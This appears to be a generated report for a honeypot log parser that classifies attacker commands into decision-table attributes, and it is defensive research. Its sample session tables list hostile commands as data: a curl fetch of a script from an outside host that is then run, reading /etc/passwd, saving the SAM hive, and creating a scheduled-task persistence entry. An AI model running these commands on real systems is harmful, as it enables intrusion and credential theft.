# Task 3.1 — Honeypot Log Parser

Generated: 2026-10-08T17:31:49.363604+00:00
Source: `sample_session.jsonl` · sessions 2 · observations 12

## What this does

Parses JSONL honeypot sessions into `Observation` records, and converts every command
into the **same 9 coarsened condition attributes** the Phase 2 decision table uses. That
reuse is the point: the granular layer must see live traffic in exactly the representation
it was analysed on, or the granules mean nothing.

Input format (one session per line):

```
{"session_id": "...", "src_ip": "...", "platform": "linux", "executor": "sh",
  "events": [{"ts": "...", "command": "...", "user": "...", "cwd": "..."}]}
```

Cowrie's native format is deliberately NOT parsed here — that is a thin adapter away, and
keeping the core format explicit makes the parser testable without a honeypot.
`session_from_technique()` builds synthetic sessions from the Atomic Red Team dataset so
Phase 3 and the Phase 4 replay harness can run before any honeypot exists.

## Parsed sessions

### `s-001` (203.0.113.7) — 8 commands

Families seen: discovery, execution, file_ops, network_transfer, other · network=True · path=True · elevation=False

| # | command | family | network | path | elevation |
|---|---|---|---|---|---|
| 0 | `whoami` | discovery | False | False | False |
| 1 | `id` | discovery | False | False | False |
| 2 | `uname -a` | discovery | False | False | False |
| 3 | `cat /etc/passwd` | file_ops | False | True | False |
| 4 | `find / -name '*.conf' 2>/dev/null` | discovery | False | True | False |
| 5 | `sudo -l` | execution | False | False | False |
| 6 | `curl -s http://198.51.100.9/p.sh -o /tmp/p.sh` | network_transfer | True | True | False |
| 7 | `chmod +x /tmp/p.sh && /tmp/p.sh` | other | False | True | False |

### `s-002` (203.0.113.8) — 4 commands

Families seen: discovery, persistence · network=False · path=True · elevation=True

| # | command | family | network | path | elevation |
|---|---|---|---|---|---|
| 0 | `whoami /priv` | discovery | False | True | False |
| 1 | `net user /domain` | discovery | False | True | False |
| 2 | `reg save HKLM\SAM sam.hiv` | persistence | False | True | True |
| 3 | `schtasks /create /tn upd /tr calc.exe /sc daily` | persistence | False | True | False |

## Condition attributes produced

`binary_family`, `platform_group`, `executor`, `elevation_required`, `has_network`, `has_pipe_or_redirect`, `has_path`, `command_length_bucket`, `arg_count_bucket`

## Note on representation consistency (a bug this task caught)

The decision table is stored as CSV, so its attributes are **strings** (`"False"`), while
live observations are built in memory from Python **bools** (`False`). Unnormalised, the
indiscernibility key of a live observation never matched any granule, so every lookup
silently returned zero candidates. `to_decision_row` now normalises booleans to the CSV
string form, and `_is_true()` is used wherever attributes are aggregated — a non-empty
string like `"False"` is truthy in Python, which made `any(...)` report `True` for
everything.
